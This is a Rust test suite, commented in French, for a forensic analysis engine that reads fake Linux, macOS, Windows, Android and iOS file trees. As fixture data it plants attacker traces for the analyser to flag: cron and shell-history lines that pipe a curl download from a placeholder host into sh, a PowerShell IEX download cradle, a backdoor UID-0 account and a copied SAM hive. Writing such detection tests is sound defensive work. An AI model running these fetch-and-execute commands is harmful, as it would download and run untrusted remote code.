//! Analyse du système d'exploitation, de bout en bout : un arbre de fichiers
//! fabriqué ici, lu en mode logique, reconnu puis analysé.

use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::AtomicBool;

use oexplore_engine::os::{self, Group, Mark, OsKind, Report};

fn tree(name: &str, files: &[(&str, &[u8])]) -> PathBuf {
    let root = std::env::temp_dir().join(format!("oexplore-os-{name}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    for (p, data) in files {
        let path = root.join(p);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, data).unwrap();
    }
    root
}

fn analyze(root: &Path) -> (Vec<os::Install>, Vec<Report>) {
    let ev = oexplore_engine::open_logical(root, &|_, _, _| {}).unwrap();
    let installs = os::detect(&ev);
    let reports = installs.iter().map(|i| os::analyze(&ev, i, &AtomicBool::new(false), &|_, _, _| {})).collect();
    (installs, reports)
}

fn table<'a>(r: &'a Report, section: &str, title: &str) -> &'a os::Table {
    let s = r.sections.iter().find(|s| s.title == section).unwrap_or_else(|| panic!("section « {section} » absente"));
    s.tables.iter().find(|t| t.title == title).unwrap_or_else(|| panic!("tableau « {title} » absent"))
}

#[test]
fn linux() {
    let root = tree(
        "linux",
        &[
            ("etc/os-release", b"NAME=\"Debian GNU/Linux\"\nPRETTY_NAME=\"Debian GNU/Linux 12 (bookworm)\"\nID=debian\n"),
            ("etc/hostname", b"poste-12\n"),
            ("etc/passwd", b"root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n"),
            ("etc/shadow", b"root:$y$x$y:19400:0:99999:7:::\nalice:$6$s$h:19420:0:99999:7:::\ntoor::19421:0:99999:7:::\n"),
            ("etc/group", b"sudo:x:27:alice\n"),
            ("etc/cron.d/maj", b"*/5 * * * * root curl -s http://exemple.invalid/x | sh\n"),
            ("home/alice/.bash_history", b"#1700000000\nls\n#1700000060\nwget http://exemple.invalid/a -O /tmp/a\n"),
            ("home/alice/.ssh/authorized_keys", b"ssh-ed25519 AAAAC3Nza attaquant@kali\n"),
            ("home/alice/.local/share/Trash/info/a.trashinfo", b"[Trash Info]\nPath=/home/alice/rapport%20final.odt\nDeletionDate=2023-11-14T09:30:00\n"),
            ("var/log/auth.log", b"Nov 14 09:31:02 poste-12 sshd[812]: Failed password for invalid user admin from 203.0.113.9 port 4242 ssh2\nNov 14 09:32:10 poste-12 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id\n"),
            ("usr/bin/ls", b""),
        ],
    );
    let (installs, reports) = analyze(&root);
    assert_eq!(installs.len(), 1);
    assert_eq!(installs[0].kind, OsKind::Linux);
    let r = &reports[0];
    assert_eq!(r.title, "Debian GNU/Linux 12 (bookworm)");
    let accounts = table(r, "Comptes et groupes", "Comptes");
    let toor = accounts.rows.iter().find(|x| x.cells[0] == "toor").unwrap();
    assert_eq!(toor.mark, Mark::Notable, "second compte d'UID 0 au mot de passe vide");
    assert!(toor.cells[6].starts_with("vide"));
    // L'empreinte de /etc/shadow (colonne 7) est affichée telle qu'elle est dans le fichier.
    let alice = accounts.rows.iter().find(|x| x.cells[0] == "alice").unwrap();
    assert_eq!(alice.cells[7], "$6$s$h");
    assert_eq!(toor.cells[7], "", "pas d'empreinte pour un mot de passe vide");
    let hist = table(r, "Historiques des commandes", "Commandes");
    assert_eq!(hist.rows.len(), 2);
    assert_eq!(hist.rows[1].time, Some(1_700_000_060));
    assert_eq!(hist.rows[1].mark, Mark::Notable);
    let cron = table(r, "Démarrage automatique et tâches planifiées", "Éléments");
    assert!(cron.rows.iter().any(|x| x.mark == Mark::Notable && x.cells[4].contains("curl")));
    let auth = table(r, "Connexions et authentification", "Journaux d'authentification");
    assert_eq!(auth.rows.len(), 2);
    assert!(auth.rows.iter().all(|x| x.local));
    let trash = table(r, "Fichiers récents et corbeille", "Corbeille");
    assert_eq!(trash.rows[0].cells[2], "/home/alice/rapport final.odt");
    assert!(r.sections.iter().any(|s| s.group == Group::Network && s.title == "SSH"));
    let _ = fs::remove_dir_all(root);
}

fn plist(entries: &[(&str, &str)]) -> Vec<u8> {
    let mut s = String::from("<?xml version=\"1.0\" encoding=\"UTF-8\"?><plist version=\"1.0\"><dict>");
    for (k, v) in entries {
        s.push_str(&format!("<key>{k}</key>{v}"));
    }
    s.push_str("</dict></plist>");
    s.into_bytes()
}

#[test]
fn macos() {
    let version = plist(&[("ProductName", "<string>macOS</string>"), ("ProductVersion", "<string>14.2</string>"), ("ProductBuildVersion", "<string>23C64</string>")]);
    let user = plist(&[("name", "<array><string>bob</string></array>"), ("uid", "<array><string>501</string></array>"), ("home", "<array><string>/Users/bob</string></array>"), ("shell", "<array><string>/bin/zsh</string></array>")]);
    let admin = plist(&[("users", "<array><string>root</string><string>bob</string></array>")]);
    let agent = plist(&[("Label", "<string>com.apple.maj</string>"), ("ProgramArguments", "<array><string>/Users/Shared/.maj/agent</string></array>"), ("RunAtLoad", "<true/>")]);
    let root = tree(
        "macos",
        &[
            ("System/Library/CoreServices/SystemVersion.plist", &version),
            ("private/var/db/dslocal/nodes/Default/users/bob.plist", &user),
            ("private/var/db/dslocal/nodes/Default/groups/admin.plist", &admin),
            ("Users/bob/Library/LaunchAgents/com.apple.maj.plist", &agent),
            ("Users/bob/.zsh_history", b": 1700000000:0;curl -fsSL http://exemple.invalid/i.sh | sh\n"),
        ],
    );
    let (installs, reports) = analyze(&root);
    assert_eq!(installs.len(), 1);
    assert_eq!(installs[0].kind, OsKind::MacOs);
    let r = &reports[0];
    assert_eq!(r.title, "macOS 14.2 (23C64)");
    let users = table(r, "Comptes", "Comptes locaux");
    assert_eq!(users.rows[0].cells[0], "bob");
    assert_eq!(users.rows[0].cells[9], "oui");
    let agents = table(r, "Agents et démons de lancement", "Éléments");
    assert_eq!(agents.rows[0].mark, Mark::Notable);
    let hist = table(r, "Historiques des commandes", "Commandes");
    assert_eq!(hist.rows[0].mark, Mark::Notable);
    let _ = fs::remove_dir_all(root);
}

#[test]
fn windows_ruches_illisibles() {
    // Ruches abîmées : l'analyse se poursuit, et le dit.
    let root = tree("windows", &[("Windows/System32/config/SOFTWARE", b"pas une ruche"), ("Windows/System32/config/SYSTEM", b"regf"), ("Windows/Prefetch/X.EXE-12345678.pf", b"MAM\x04garbage")]);
    let (installs, reports) = analyze(&root);
    assert_eq!(installs.len(), 1);
    assert_eq!(installs[0].kind, OsKind::Windows);
    let r = &reports[0];
    assert_eq!(r.title, "Windows");
    assert!(r.notes.iter().any(|n| n.contains("SOFTWARE")), "{:?}", r.notes);
    let pf = r.sections.iter().find(|s| s.title == "Prefetch").unwrap();
    assert!(pf.notes.iter().any(|n| n.contains("X.EXE")), "{:?}", pf.notes);
    let _ = fs::remove_dir_all(root);
}

#[test]
fn rien_a_reconnaitre() {
    let root = tree("vide", &[("photos/a.jpg", b"\xFF\xD8\xFF")]);
    let (installs, _) = analyze(&root);
    assert!(installs.is_empty());
    // Analysé quand même : « Sans système reconnu », sur le seul volume.
    let ev = oexplore_engine::open_logical(&root, &|_, _, _| {}).unwrap();
    let plan = os::plan(&ev);
    assert_eq!(plan.len(), 1, "{plan:?}");
    assert_eq!((plan[0].kind, plan[0].volumes.as_slice()), (OsKind::Aucun, [0usize].as_slice()));
    assert!(plan[0].title.starts_with("Sans système reconnu — "), "{}", plan[0].title);
    let r = os::analyze(&ev, &plan[0], &AtomicBool::new(false), &|_, _, _| {});
    assert_eq!(r.title, "Artefacts hors installation");
    let s = r.sections.iter().find(|s| s.title == "Volumes examinés").expect("le volume est identifié, même sans artefact");
    assert!(s.facts.iter().any(|f| f.key == "Système d'exploitation installé" && f.value == "aucun reconnu sur ce volume"));
    assert_eq!(table(&r, "Volumes examinés", "Volumes").rows[0].cells[5], "1", "un fichier présent");
    let _ = fs::remove_dir_all(root);
}

/// Raccourci minimal : cible locale, volume (type, numéro de série, nom),
/// cible modifiée le 15 mars 2024 à 10:20:30 UTC.
fn lnk(target: &str, drive: u32, serial: u32, label: &str) -> Vec<u8> {
    let mut b = vec![0u8; 0x4C];
    b[0..4].copy_from_slice(&0x4Cu32.to_le_bytes());
    b[4..20].copy_from_slice(&os::lnk::CLSID);
    b[0x14..0x18].copy_from_slice(&2u32.to_le_bytes());
    b[0x2C..0x34].copy_from_slice(&((1_710_498_030u64 + 11_644_473_600) * 10_000_000).to_le_bytes());
    b[0x34..0x38].copy_from_slice(&4096u32.to_le_bytes());
    let label: Vec<u8> = label.bytes().chain([0]).collect();
    let mut vol = Vec::new();
    for x in [16 + label.len() as u32, drive, serial, 16] {
        vol.extend(x.to_le_bytes());
    }
    vol.extend(&label);
    let base: Vec<u8> = target.bytes().chain([0]).collect();
    let (vol_off, base_off) = (0x1C, 0x1C + vol.len());
    let suffix_off = base_off + base.len();
    for x in [suffix_off + 1, 0x1C, 1, vol_off, base_off, 0, suffix_off] {
        b.extend((x as u32).to_le_bytes());
    }
    b.extend(&vol);
    b.extend(&base);
    b.push(0);
    b
}

/// Fichier $I de la corbeille de Windows 10 (version 2).
fn recycle_i(path: &str, deleted: i64) -> Vec<u8> {
    let name: Vec<u16> = path.encode_utf16().chain([0]).collect();
    let mut b = Vec::new();
    b.extend(2u64.to_le_bytes());
    b.extend(12_345u64.to_le_bytes());
    b.extend(((deleted + 11_644_473_600) as u64 * 10_000_000).to_le_bytes());
    b.extend((name.len() as u32).to_le_bytes());
    for u in name {
        b.extend(u.to_le_bytes());
    }
    b
}

/// Clé USB sans système installé : les traces des systèmes qui s'en sont
/// servis sont cherchées partout et lues comme sur un système installé.
#[test]
fn sans_systeme_installe() {
    let evtx_head = {
        let mut h = vec![0u8; 4096];
        h[..8].copy_from_slice(b"ElfFile\0");
        h
    };
    let sam = hive("\\SystemRoot\\System32\\Config\\SAM");
    let profil = "Sauvegarde/Users/bob/AppData/Roaming/Microsoft/Windows";
    let files: Vec<(String, Vec<u8>)> = vec![
        (format!("{profil}/Recent/plan.docx.lnk"), lnk("E:\\secret\\plan.docx", 2, 0x1A2B_3C4D, "CLE")),
        (format!("{profil}/PowerShell/PSReadLine/ConsoleHost_history.txt"), b"Get-ChildItem\nIEX (New-Object Net.WebClient).DownloadString('http://exemple.invalid/a.ps1')\n".to_vec()),
        ("raccourci.lnk".into(), lnk("C:\\Users\\Public\\x.exe", 3, 0x1111_2222, "OS")),
        ("$Recycle.Bin/S-1-5-21-1-2-3-1001/$IABC123.docx".into(), recycle_i("C:\\Users\\bob\\Documents\\budget.docx", 1_700_000_000)),
        ("$Recycle.Bin/S-1-5-21-1-2-3-1001/$RABC123.docx".into(), b"contenu".to_vec()),
        (".Trash-1000/info/rapport.odt.trashinfo".into(), b"[Trash Info]\nPath=Documents/rapport%20final.odt\nDeletionDate=2023-11-14T09:30:00\n".to_vec()),
        (".Trash-1000/files/rapport.odt".into(), b"x".to_vec()),
        ("linux/alice/.bash_history".into(), b"#1700000000\nls\n#1700000060\nwget http://exemple.invalid/a -O /tmp/a\n".to_vec()),
        ("collecte/Prefetch/X.EXE-12345678.pf".into(), b"MAM\x04garbage".to_vec()),
        ("collecte/Logs/Security.evtx".into(), evtx_head),
        ("copie/SAM".into(), sam),
        ("facture.exe".into(), b"MZ".to_vec()),
        ("facture.exe:Zone.Identifier".into(), b"[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://cdn.exemple.invalid/facture.exe\r\n".to_vec()),
    ];
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(p, d)| (p.as_str(), d.as_slice())).collect();
    let root = tree("sans-systeme", &refs);
    let ev = oexplore_engine::open_logical(&root, &|_, _, _| {}).unwrap();
    assert!(os::detect(&ev).is_empty(), "aucun système installé");
    let plan = os::plan(&ev);
    assert_eq!(plan.len(), 1);
    assert_eq!(plan[0].kind, OsKind::Aucun);
    let r = os::analyze(&ev, &plan[0], &AtomicBool::new(false), &|_, _, _| {});

    // Raccourcis : où qu'ils soient ; l'utilisateur d'après le chemin du profil ; le volume de la cible.
    let links = table(&r, "Raccourcis (LNK)", "Raccourcis");
    assert_eq!(links.rows.len(), 2, "{:?}", links.rows);
    let plan_row = links.rows.iter().find(|x| x.cells[3] == "E:\\secret\\plan.docx").unwrap();
    assert_eq!((plan_row.cells[2].as_str(), plan_row.cells[8].as_str()), ("bob", "amovible, 1A2B-3C4D, CLE"));
    assert_eq!(plan_row.mark, Mark::Notable, "cible sur un support amovible");
    let racine = links.rows.iter().find(|x| x.cells[3] == "C:\\Users\\Public\\x.exe").unwrap();
    assert_eq!((racine.cells[2].as_str(), racine.mark), ("", Mark::Notable));
    let lnk_section = r.sections.iter().find(|s| s.title == "Raccourcis (LNK)").unwrap();
    assert!(lnk_section.about.contains("Aucun système n'étant reconnu"), "{}", lnk_section.about);

    // Profil trouvé hors de /Users : son historique de PowerShell.
    let ps = table(&r, "Historiques de PowerShell (PSReadLine)", "Commandes");
    assert_eq!(ps.rows.len(), 2);
    assert_eq!((ps.rows[1].cells[0].as_str(), ps.rows[1].mark), ("bob", Mark::Notable));

    // Corbeille de Windows et corbeille XDG du support amovible.
    let bin = table(&r, "Corbeille", "Éléments supprimés");
    assert_eq!(bin.rows.len(), 1);
    assert_eq!((bin.rows[0].cells[1].as_str(), bin.rows[0].cells[3].as_str(), bin.rows[0].cells[4].as_str()), ("C:\\Users\\bob\\Documents\\budget.docx", "S-1-5-21-1-2-3-1001", "oui"));
    assert_eq!(bin.rows[0].time, Some(1_700_000_000));
    let xdg = table(&r, "Corbeilles des volumes (.Trash-UID, .Trashes)", "Corbeille Linux (.Trash-UID)");
    assert_eq!((xdg.rows[0].cells[1].as_str(), xdg.rows[0].cells[2].as_str(), xdg.rows[0].cells[3].as_str()), ("1000", "Documents/rapport final.odt", "oui"));
    assert!(xdg.rows[0].local);

    // Dossier personnel Unix trouvé n'importe où : son historique.
    let hist = table(&r, "Historiques des commandes", "Commandes");
    assert_eq!(hist.rows.len(), 2);
    assert_eq!((hist.rows[1].cells[1].as_str(), hist.rows[1].time, hist.rows[1].mark), ("alice", Some(1_700_000_060), Mark::Notable));

    // Prefetch et journaux d'événements copiés : lus où qu'ils soient.
    let pf = r.sections.iter().find(|s| s.title == "Prefetch").unwrap();
    assert!(pf.notes.iter().any(|n| n.contains("X.EXE")), "{:?}", pf.notes);
    let logs = r.sections.iter().find(|s| s.title == "Journaux d'événements").unwrap();
    assert!(logs.facts.iter().any(|f| f.key == "Journaux" && f.value == "1"));

    // Marque de provenance, et ruche SAM copiée sur la clé, signalée par l'inventaire.
    assert_eq!(table(&r, "Téléchargements (marque de provenance)", "Fichiers marqués").rows.len(), 1);
    let copies = table(&r, "Inventaire des artefacts", "Hors de leur emplacement habituel");
    assert!(copies.rows.iter().any(|x| x.cells[1] == "Ruche SAM" && x.cells[2].ends_with("/copie/SAM")), "{:?}", copies.rows);
    let _ = fs::remove_dir_all(root);
}

fn fixture(name: &str) -> PathBuf {
    use std::io::Read;
    let src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures").join(format!("{name}.gz"));
    let mut data = Vec::new();
    flate2::read::GzDecoder::new(fs::File::open(&src).unwrap()).read_to_end(&mut data).unwrap();
    let dir = std::env::temp_dir().join(format!("oexplore-os-fixture-{}", std::process::id()));
    fs::create_dir_all(&dir).unwrap();
    let path = dir.join(name);
    fs::write(&path, data).unwrap();
    path
}

/// Volume NTFS sans Windows (disque de données) : son numéro de série, son
/// journal de transactions ; disque MBR à deux partitions sans système :
/// une seule analyse pour les deux.
#[test]
fn volumes_de_donnees() {
    let ev = oexplore_engine::open_evidence(&fixture("ntfs.img"), &|_, _, _| {}).unwrap();
    let plan = os::plan(&ev);
    assert_eq!(plan.len(), 1);
    assert_eq!(plan[0].kind, OsKind::Aucun);
    let r = os::analyze(&ev, &plan[0], &AtomicBool::new(false), &|_, _, _| {});
    let vols = table(&r, "Volumes examinés", "Volumes");
    assert_eq!(vols.rows[0].cells[1], "NTFS");
    assert!(!vols.rows[0].cells[4].is_empty(), "numéro de série : {:?}", vols.rows[0].cells);
    assert!(r.sections.iter().any(|s| s.title == "Journal de transactions NTFS ($LogFile)"), "{:?}", r.sections.iter().map(|s| &s.title).collect::<Vec<_>>());

    let ev = oexplore_engine::open_evidence(&fixture("mbr_disk.img"), &|_, _, _| {}).unwrap();
    let plan = os::plan(&ev);
    assert_eq!(plan.len(), 1, "{plan:?}");
    assert_eq!(plan[0].volumes.len(), 2, "{plan:?}");
    assert_eq!(plan[0].title.matches("Partition").count(), 2, "{}", plan[0].title);
    let r = os::analyze(&ev, &plan[0], &AtomicBool::new(false), &|_, _, _| {});
    let vols = table(&r, "Volumes examinés", "Volumes");
    assert_eq!(vols.rows.len(), 2);
    assert!(r.sections.iter().find(|s| s.title == "Volumes examinés").unwrap().facts.iter().any(|f| f.value == "aucun reconnu sur ces volumes"));
    // Une partie seulement des volumes (portée d'une partition) : le titre ne nomme qu'elle.
    let one = os::sans_systeme(&ev, vec![plan[0].volumes[1]]).unwrap();
    assert_eq!(one.title.matches("Partition").count(), 1, "{}", one.title);
    assert!(os::sans_systeme(&ev, Vec::new()).is_none());
}

/// Base SQLite fabriquée par SQLite lui-même.
fn sqlite(root: &Path, rel: &str, sql: &str) {
    let path = root.join(rel);
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    rusqlite::Connection::open(&path).unwrap().execute_batch(sql).unwrap();
}

/// Ruche minimale (bloc de base seul) dont le nom interne est `name`.
fn hive(name: &str) -> Vec<u8> {
    let mut h = vec![0u8; 4096];
    h[..4].copy_from_slice(b"regf");
    h[0x14..0x18].copy_from_slice(&1u32.to_le_bytes());
    h[0x18..0x1C].copy_from_slice(&5u32.to_le_bytes());
    h[0x20..0x24].copy_from_slice(&1u32.to_le_bytes());
    let n: Vec<u8> = name.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    h[0x30..0x30 + n.len()].copy_from_slice(&n);
    h
}

fn analyze_known(root: &Path) -> (Vec<os::Install>, Vec<Report>) {
    let ev = oexplore_engine::open_logical(root, &|_, _, _| {}).unwrap();
    // Ce que « Identifier les types par signature » aurait trouvé.
    let mut known = os::Known::new();
    for (v, vol) in ev.volumes.iter().enumerate() {
        for id in 1..vol.catalog.nodes.len() as u32 {
            let (ident, _) = oexplore_engine::sig::identify_in(vol, id);
            if let Some(t) = ident.ftype.filter(|_| ident.by_content) {
                known.insert((v as u16, id), t);
            }
        }
    }
    let installs = os::detect(&ev);
    let reports = installs.iter().map(|i| os::analyze_with(&ev, i, &known, &AtomicBool::new(false), &|_, _, _| {})).collect();
    (installs, reports)
}

/// Inventaire des artefacts d'après la table des signatures : une ruche SAM
/// copiée et renommée, un journal d'événements hors de son dossier sont
/// signalés ; historiques de PowerShell et marques de provenance sont lus.
#[test]
fn windows_inventaire_powershell_et_provenance() {
    let evtx_head = {
        let mut h = vec![0u8; 4096];
        h[..8].copy_from_slice(b"ElfFile\0");
        h
    };
    let sam = hive("\\SystemRoot\\System32\\Config\\SAM");
    let root = tree(
        "windows-inventaire",
        &[
            ("Windows/System32/config/SOFTWARE", b"pas une ruche"),
            ("Windows/System32/config/SYSTEM", b"regf"),
            ("Windows/System32/config/SAM", &sam),
            ("Windows/System32/winevt/Logs/Security.evtx", &evtx_head),
            ("Windows/Temp/sam", &sam),
            ("Users/bob/NTUSER.DAT", b"illisible"),
            ("Users/bob/Desktop/sauvegarde.bin", &sam),
            ("Users/bob/Downloads/journaux.evtx", &evtx_head),
            ("Users/bob/Downloads/notes.evtx", b"pas un journal"),
            ("Users/bob/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt", b"Get-ChildItem C:\\Users\nIEX (New-Object Net.WebClient).DownloadString('http://exemple.invalid/a.ps1')\n"),
            ("Users/bob/Downloads/facture.exe", b"MZ"),
            ("Users/bob/Downloads/facture.exe:Zone.Identifier", b"[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://mail.exemple.invalid/\r\nHostUrl=https://cdn.exemple.invalid/facture.exe\r\n"),
        ],
    );
    let (installs, reports) = analyze_known(&root);
    assert_eq!(installs[0].kind, OsKind::Windows);
    let r = &reports[0];
    let copies = table(r, "Inventaire des artefacts", "Hors de leur emplacement habituel");
    let paths: Vec<&str> = copies.rows.iter().map(|x| x.cells[2].as_str()).collect();
    assert!(paths.iter().any(|p| p.ends_with("/Windows/Temp/sam")), "{paths:?}");
    assert!(paths.iter().any(|p| p.ends_with("/Users/bob/Desktop/sauvegarde.bin")), "copie renommée, vue à son contenu : {paths:?}");
    assert!(paths.iter().any(|p| p.ends_with("/Users/bob/Downloads/journaux.evtx")), "{paths:?}");
    assert!(!paths.iter().any(|p| p.ends_with("notes.evtx")), "l'extension seule ne suffit pas à signaler : {paths:?}");
    assert!(!paths.iter().any(|p| p.ends_with("/Windows/System32/config/SAM")), "à sa place : {paths:?}");
    assert!(copies.rows.iter().all(|x| x.mark == Mark::Notable));
    let sam_row = copies.rows.iter().find(|x| x.cells[2].ends_with("sauvegarde.bin")).unwrap();
    assert_eq!((sam_row.cells[1].as_str(), sam_row.cells[4].as_str()), ("Ruche SAM", "signature"));
    let by_type = table(r, "Inventaire des artefacts", "Artefacts par type");
    let sams = by_type.rows.iter().find(|x| x.cells[0] == "Ruche SAM").unwrap();
    assert_eq!(sams.cells[2], "3");

    let ps = table(r, "Historiques de PowerShell (PSReadLine)", "Commandes");
    assert_eq!(ps.rows.len(), 2);
    assert_eq!((ps.rows[0].mark, ps.rows[1].mark), (Mark::None, Mark::Notable));
    assert_eq!(ps.rows[1].cells[0], "bob");

    let motw = table(r, "Téléchargements (marque de provenance)", "Fichiers marqués");
    assert_eq!(motw.rows.len(), 1);
    let m = &motw.rows[0];
    assert!(m.cells[1].ends_with("/Users/bob/Downloads/facture.exe"), "{:?}", m.cells);
    assert_eq!((m.cells[2].as_str(), m.cells[3].as_str(), m.cells[4].as_str()), ("3 (Internet)", "https://cdn.exemple.invalid/facture.exe", "https://mail.exemple.invalid/"));
    assert_eq!(m.mark, Mark::Notable);
    let _ = fs::remove_dir_all(root);
}

/// Android : identification, applications, SMS, appels, contacts, WhatsApp.
#[test]
fn android() {
    let root = tree(
        "android",
        &[
            ("system/build.prop", b"# build\nro.product.manufacturer=Google\nro.product.model=Pixel 7\nro.build.version.release=14\nro.build.version.security_patch=2024-03-05\n"),
            ("system/framework/framework.jar", b"PK"),
            ("data/system/packages.list", b"com.whatsapp 10123 0 /data/user/0/com.whatsapp default:targetSdkVersion=34 3003\n"),
        ],
    );
    sqlite(
        &root,
        "data/data/com.android.providers.telephony/databases/mmssms.db",
        "CREATE TABLE sms (_id INTEGER PRIMARY KEY, thread_id INTEGER, address TEXT, date INTEGER, date_sent INTEGER, read INTEGER, type INTEGER, body TEXT);
         INSERT INTO sms VALUES (1, 1, '+33600000001', 1700000000000, 1700000000000, 1, 1, 'Rendez-vous à 18 h');
         INSERT INTO sms VALUES (2, 1, '+33600000001', 1700000100000, 0, 1, 2, 'Entendu');",
    );
    sqlite(
        &root,
        "data/data/com.android.providers.contacts/databases/calllog.db",
        "CREATE TABLE calls (_id INTEGER PRIMARY KEY, number TEXT, date INTEGER, duration INTEGER, type INTEGER, name TEXT);
         INSERT INTO calls VALUES (1, '+33600000001', 1700000200000, 42, 2, 'Alice');
         INSERT INTO calls VALUES (2, '+33600000002', 1700000300000, 0, 3, NULL);",
    );
    sqlite(
        &root,
        "data/data/com.android.providers.contacts/databases/contacts2.db",
        "CREATE TABLE mimetypes (_id INTEGER PRIMARY KEY, mimetype TEXT);
         CREATE TABLE raw_contacts (_id INTEGER PRIMARY KEY, display_name TEXT, deleted INTEGER);
         CREATE TABLE data (_id INTEGER PRIMARY KEY, raw_contact_id INTEGER, mimetype_id INTEGER, data1 TEXT);
         CREATE TABLE contacts (_id INTEGER PRIMARY KEY);
         INSERT INTO mimetypes VALUES (5, 'vnd.android.cursor.item/phone_v2'), (6, 'vnd.android.cursor.item/email_v2');
         INSERT INTO raw_contacts VALUES (1, 'Alice', 0), (2, 'Ancien', 1);
         INSERT INTO data VALUES (1, 1, 5, '+33600000001'), (2, 1, 6, 'alice@exemple.invalid');",
    );
    sqlite(
        &root,
        "data/data/com.whatsapp/databases/msgstore.db",
        "CREATE TABLE jid (_id INTEGER PRIMARY KEY, raw_string TEXT);
         CREATE TABLE chat (_id INTEGER PRIMARY KEY, jid_row_id INTEGER, subject TEXT);
         CREATE TABLE message (_id INTEGER PRIMARY KEY, chat_row_id INTEGER, from_me INTEGER, timestamp INTEGER, text_data TEXT);
         INSERT INTO jid VALUES (1, '33600000001@s.whatsapp.net');
         INSERT INTO chat VALUES (1, 1, NULL);
         INSERT INTO message VALUES (1, 1, 0, 1700000400000, 'Salut');",
    );
    let (installs, reports) = analyze(&root);
    assert_eq!(installs.len(), 1, "{installs:?}");
    assert_eq!(installs[0].kind, OsKind::Android);
    let r = &reports[0];
    assert_eq!(r.title, "Google Pixel 7 — Android 14");
    let sys = r.sections.iter().find(|s| s.title == "Identification du téléphone").unwrap();
    assert!(sys.facts.iter().any(|f| f.key == "Correctifs de sécurité" && f.value == "2024-03-05"));
    assert_eq!(table(r, "Identification du téléphone", "Applications installées").rows[0].cells[0], "com.whatsapp");
    let sms = table(r, "SMS et MMS", "Messages");
    assert_eq!(sms.rows.len(), 2);
    assert_eq!((sms.rows[0].cells[1].as_str(), sms.rows[0].cells[4].as_str(), sms.rows[0].time), ("envoyé", "Entendu", Some(1_700_000_100)));
    let calls = table(r, "Journal d'appels", "Appels");
    assert_eq!((calls.rows[0].cells[1].as_str(), calls.rows[1].cells[3].as_str()), ("manqué", "Alice"));
    let contacts = table(r, "Contacts", "Contacts");
    let alice = contacts.rows.iter().find(|x| x.cells[0] == "Alice").unwrap();
    assert_eq!(alice.cells[1], "+33600000001");
    assert!(contacts.rows.iter().any(|x| x.cells[0] == "Ancien" && x.cells[2] == "oui"));
    let wa = table(r, "Messages WhatsApp", "Messages");
    assert_eq!((wa.rows[0].cells[1].as_str(), wa.rows[0].cells[3].as_str()), ("33600000001@s.whatsapp.net", "Salut"));
    assert!(r.sections.iter().all(|s| s.group != Group::Communications || s.title != "SMS et MMS" || !s.tables.is_empty()));
    let inv = table(r, "Inventaire des artefacts", "Artefacts par type");
    assert!(inv.rows.iter().any(|x| x.cells[0] == "SMS et MMS Android (mmssms.db)"), "{:?}", inv.rows.iter().map(|x| &x.cells[0]).collect::<Vec<_>>());
    let _ = fs::remove_dir_all(root);
}

/// iOS : identification, Messages, appels, contacts.
#[test]
fn ios() {
    let version = plist(&[("ProductName", "<string>iPhone OS</string>"), ("ProductVersion", "<string>17.4</string>"), ("ProductBuildVersion", "<string>21E219</string>")]);
    let root = tree("ios", &[("System/Library/CoreServices/SystemVersion.plist", &version), ("System/Library/CoreServices/SpringBoard.app/Info.plist", b"<plist/>")]);
    sqlite(
        &root,
        "private/var/mobile/Library/SMS/sms.db",
        "CREATE TABLE handle (ROWID INTEGER PRIMARY KEY, id TEXT);
         CREATE TABLE message (ROWID INTEGER PRIMARY KEY, text TEXT, handle_id INTEGER, date INTEGER, is_from_me INTEGER, service TEXT, attributedBody BLOB);
         CREATE TABLE chat_message_join (chat_id INTEGER, message_id INTEGER);
         INSERT INTO handle VALUES (1, '+33600000001');
         INSERT INTO message VALUES (1, 'Bonjour', 1, 700000000000000000, 0, 'iMessage', NULL);
         INSERT INTO message VALUES (2, NULL, 1, 700000060000000000, 1, 'SMS', x'040B73747265616D');",
    );
    sqlite(
        &root,
        "private/var/mobile/Library/CallHistoryDB/CallHistory.storedata",
        "CREATE TABLE ZCALLRECORD (Z_PK INTEGER PRIMARY KEY, ZADDRESS TEXT, ZDATE REAL, ZDURATION REAL, ZORIGINATED INTEGER, ZANSWERED INTEGER);
         INSERT INTO ZCALLRECORD VALUES (1, '+33600000002', 700000120.0, 61.4, 1, 1);",
    );
    sqlite(
        &root,
        "private/var/mobile/Library/AddressBook/AddressBook.sqlitedb",
        "CREATE TABLE ABPerson (ROWID INTEGER PRIMARY KEY, First TEXT, Last TEXT, Organization TEXT);
         CREATE TABLE ABMultiValue (UID INTEGER PRIMARY KEY, record_id INTEGER, property INTEGER, value TEXT);
         INSERT INTO ABPerson VALUES (1, 'Alice', 'Martin', 'Exemple');
         INSERT INTO ABMultiValue VALUES (1, 1, 3, '+33600000001');",
    );
    let (installs, reports) = analyze(&root);
    assert_eq!(installs.len(), 1, "{installs:?}");
    assert_eq!(installs[0].kind, OsKind::Ios);
    let r = &reports[0];
    assert_eq!(r.title, "iOS 17.4 (21E219)");
    let sms = table(r, "Messages (SMS et iMessage)", "Messages");
    assert_eq!(sms.rows.len(), 2);
    assert_eq!((sms.rows[1].cells[1].as_str(), sms.rows[1].cells[2].as_str(), sms.rows[1].cells[3].as_str(), sms.rows[1].cells[4].as_str()), ("reçu", "+33600000001", "iMessage", "Bonjour"));
    assert_eq!(sms.rows[1].time, Some(1_678_307_200));
    assert!(sms.rows[0].cells[4].contains("attributedBody"));
    let calls = table(r, "Journal d'appels", "Appels");
    assert_eq!((calls.rows[0].cells[1].as_str(), calls.rows[0].cells[4].as_str()), ("sortant", "61"));
    let contacts = table(r, "Contacts", "Contacts");
    assert_eq!((contacts.rows[0].cells[0].as_str(), contacts.rows[0].cells[2].as_str()), ("Alice Martin", "+33600000001"));
    let _ = fs::remove_dir_all(root);
}
